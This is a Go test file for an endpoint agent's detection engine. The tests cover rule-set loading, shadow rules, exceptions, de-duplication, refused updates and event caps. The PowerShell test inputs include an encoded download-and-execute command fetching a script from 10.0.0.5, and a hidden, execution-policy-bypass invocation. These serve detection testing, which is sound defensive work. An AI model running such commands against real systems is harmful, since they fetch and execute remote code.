package detect

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/securityiq/agent/internal/events"
	"github.com/securityiq/agent/internal/module"
	"github.com/securityiq/agent/internal/module/moduletest"
)

var libraryDir = filepath.Join("..", "..", "..", "..", "..", "content", "detections")

// librarySet wraps library rules as a rule set with the given lifecycle.
func librarySet(t *testing.T, version string, lifecycle map[string]string, exceptions string) []byte {
	t.Helper()
	var rules []json.RawMessage
	for id, lc := range lifecycle {
		plat := "windows"
		if strings.Contains(id, "-LNX-") {
			plat = "linux"
		}
		b, err := os.ReadFile(filepath.Join(libraryDir, "rules", plat, id+".json"))
		if err != nil {
			t.Fatal(err)
		}
		var r map[string]interface{}
		_ = json.Unmarshal(b, &r)
		r["lifecycle"] = lc
		out, _ := json.Marshal(r)
		rules = append(rules, out)
	}
	doc, _ := json.Marshal(map[string]interface{}{"format": "securityiq.detection-rules/v1", "version": version,
		"issued_at": "2026-12-24T00:00:00Z", "library_version": "1.0.0", "rules": rules, "exceptions": json.RawMessage(exceptions)})
	return doc
}

func encodePS(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, 2*len(u))
	for i, c := range u {
		b[2*i], b[2*i+1] = byte(c), byte(c>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func psEvent(cmd string) events.Event {
	return events.Event{ID: events.NewID(time.Now()), Type: events.ProcessStart, Severity: events.SevInfo, OccurredAt: time.Now(),
		DeviceID: "dev-1", Module: "telemetry", User: "QG\\alice",
		Process: &events.Process{PID: 10, Name: "powershell.exe", CmdLine: cmd, ParentName: "explorer.exe"}}
}

func start(t *testing.T, rt *moduletest.Runtime) *Module {
	t.Helper()
	m := New()
	m.platform = "windows"
	if err := m.Start(context.Background(), rt); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = m.Stop(context.Background()) })
	return m
}

func waitEvents(t *testing.T, rt *moduletest.Runtime, n int) []events.Event {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		var out []events.Event
		for _, e := range rt.Events() {
			if e.Type == events.Detection {
				out = append(out, e)
			}
		}
		if len(out) >= n {
			return out
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("expected %d detection events, got %v", n, rt.Events())
	return nil
}

func TestNoRuleSetFailsClosed(t *testing.T) {
	rt := &moduletest.Runtime{Device: "dev-1"}
	m := start(t, rt)
	m.Observe(psEvent("powershell -enc " + encodePS("Write-Output 1")))
	time.Sleep(50 * time.Millisecond)
	if len(rt.Events()) != 0 {
		t.Fatal("emitted without a rule set")
	}
	if h := m.Health(); h.State != module.Degraded || !strings.Contains(h.Detail, "no detection rule set") {
		t.Fatalf("health %+v", h)
	}
	// A set the runtime cannot verify is refused, nothing is evaluated.
	rt.Artefacts = map[string]moduletest.Artefact{module.ArtefactDetectionRules: {Err: os.ErrPermission}}
	m.ArtefactInstalled(module.ArtefactDetectionRules, "dr-1")
	time.Sleep(50 * time.Millisecond)
	if h := m.Health(); h.State != module.Degraded || !strings.Contains(h.Detail, "refused") {
		t.Fatalf("health %+v", h)
	}
}

func TestDetectionEventsLifecycleExceptionsAndDedup(t *testing.T) {
	exc := `[{"id":"exc-1","rule":"SIQ-WIN-EXEC-004","field":"process.parent_name","op":"equals","value":"explorer.exe","expires_at":"2099-01-01T00:00:00Z"}]`
	set := librarySet(t, "dr-7", map[string]string{"SIQ-WIN-EXEC-001": "active", "SIQ-WIN-EXEC-002": "shadow", "SIQ-WIN-EXEC-004": "active"}, exc)
	rt := &moduletest.Runtime{Device: "dev-1", Module: Name, Artefacts: map[string]moduletest.Artefact{module.ArtefactDetectionRules: {Data: set, Version: "dr-7"}}}
	m := start(t, rt)
	if h := m.Health(); h.State != module.Healthy || !strings.Contains(h.Detail, "ruleset:dr-7 rules:3") {
		t.Fatalf("health %+v", h)
	}
	enc := psEvent("powershell.exe -NoProfile -EncodedCommand " + encodePS("iex (iwr http://10.0.0.5/b.ps1).Content"))
	m.Observe(enc)
	m.Observe(enc)                                                            // same anchor within 60 s: de-duplicated
	m.Observe(psEvent("powershell.exe -w hidden -ep bypass -File C:\\x.ps1")) // excepted
	got := waitEvents(t, rt, 2)
	time.Sleep(50 * time.Millisecond)
	if n := len(waitEvents(t, rt, 2)); n != 2 {
		t.Fatalf("%d detection events, want 2 (dedup and exception)", n)
	}
	byRule := map[string]events.Event{}
	for _, e := range got {
		if err := e.Validate(); err != nil {
			t.Fatalf("invalid event: %v", err)
		}
		byRule[e.Rule.ID] = e
	}
	a := byRule["SIQ-WIN-EXEC-001"]
	if a.Rule == nil || a.Rule.MitreTechnique != "T1059.001" || a.Rule.MitreTactic != "execution" || a.Severity != events.SevHigh ||
		a.Raw["engine"] != "sdr" || a.Raw["lifecycle"] != "active" || a.Raw["ruleset_version"] != "dr-7" ||
		a.Raw["anchor_event_key"] != enc.ID || a.Process == nil || a.Process.CmdLine != enc.Process.CmdLine || a.User != "QG\\alice" {
		t.Fatalf("detection %+v raw %v", a, a.Raw)
	}
	if s := byRule["SIQ-WIN-EXEC-002"]; s.Raw["lifecycle"] != "shadow" {
		t.Fatalf("shadow hit %+v", s.Raw)
	}
	h := m.Health()
	if !strings.Contains(h.Detail, "suppressed:1") || !strings.Contains(h.Detail, "shadow:1") || !strings.Contains(h.Detail, "detections:1") {
		t.Fatalf("health %s", h.Detail)
	}
}

func TestRefusedUpdateKeepsPreviousSet(t *testing.T) {
	good := librarySet(t, "dr-1", map[string]string{"SIQ-WIN-EXEC-001": "active"}, `[]`)
	rt := &moduletest.Runtime{Device: "dev-1", Artefacts: map[string]moduletest.Artefact{module.ArtefactDetectionRules: {Data: good, Version: "dr-1"}}}
	m := start(t, rt)
	bad := strings.Replace(string(librarySet(t, "dr-2", map[string]string{"SIQ-WIN-EXEC-001": "active"}, `[]`)), `"condition":"sel_ps and sel_enc"`, `"condition":"sel_ps and"`, 1)
	rt.Artefacts = map[string]moduletest.Artefact{module.ArtefactDetectionRules: {Data: []byte(bad), Version: "dr-2"}}
	m.ArtefactInstalled(module.ArtefactDetectionRules, "dr-2")
	time.Sleep(100 * time.Millisecond)
	h := m.Health()
	if !strings.Contains(h.Detail, "ruleset:dr-1") || !strings.Contains(h.Detail, "refused") {
		t.Fatalf("health %+v", h)
	}
	m.Observe(psEvent("powershell -enc " + encodePS("Write-Output 'still protected'")))
	waitEvents(t, rt, 1)
	// A version mismatch between body and release is refused too.
	rt.Artefacts = map[string]moduletest.Artefact{module.ArtefactDetectionRules: {Data: good, Version: "dr-9"}}
	m.ArtefactInstalled(module.ArtefactDetectionRules, "dr-9")
	time.Sleep(100 * time.Millisecond)
	if h := m.Health(); !strings.Contains(h.Detail, "release says") {
		t.Fatalf("health %+v", h)
	}
}

func TestBudgetAndCaps(t *testing.T) {
	set := librarySet(t, "dr-1", map[string]string{"SIQ-WIN-PERS-008": "active", "SIQ-WIN-EXEC-001": "active"}, `[]`)
	rt := &moduletest.Runtime{Device: "dev-1", Deny: true, Artefacts: map[string]moduletest.Artefact{module.ArtefactDetectionRules: {Data: set, Version: "dr-1"}}}
	m := start(t, rt)
	// Optional type (file_create) skipped under budget pressure.
	m.Observe(events.Event{ID: "f1", Type: events.FileCreate, Severity: events.SevInfo, OccurredAt: time.Now(), DeviceID: "dev-1", Module: "telemetry",
		File: &events.File{Path: "C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"}})
	// Essential type still evaluated; caps: 25 distinct anchors, at most 20 per rule per minute.
	for i := 0; i < 25; i++ {
		m.Observe(psEvent("powershell -enc " + encodePS("Write-Output "+strings.Repeat("x", i+1))))
	}
	waitEvents(t, rt, 20)
	time.Sleep(100 * time.Millisecond)
	h := m.Health()
	if !strings.Contains(h.Detail, "budget_skipped:1") || !strings.Contains(h.Detail, "capped:5") || !strings.Contains(h.Detail, "detections:20") {
		t.Fatalf("health %s", h.Detail)
	}
}
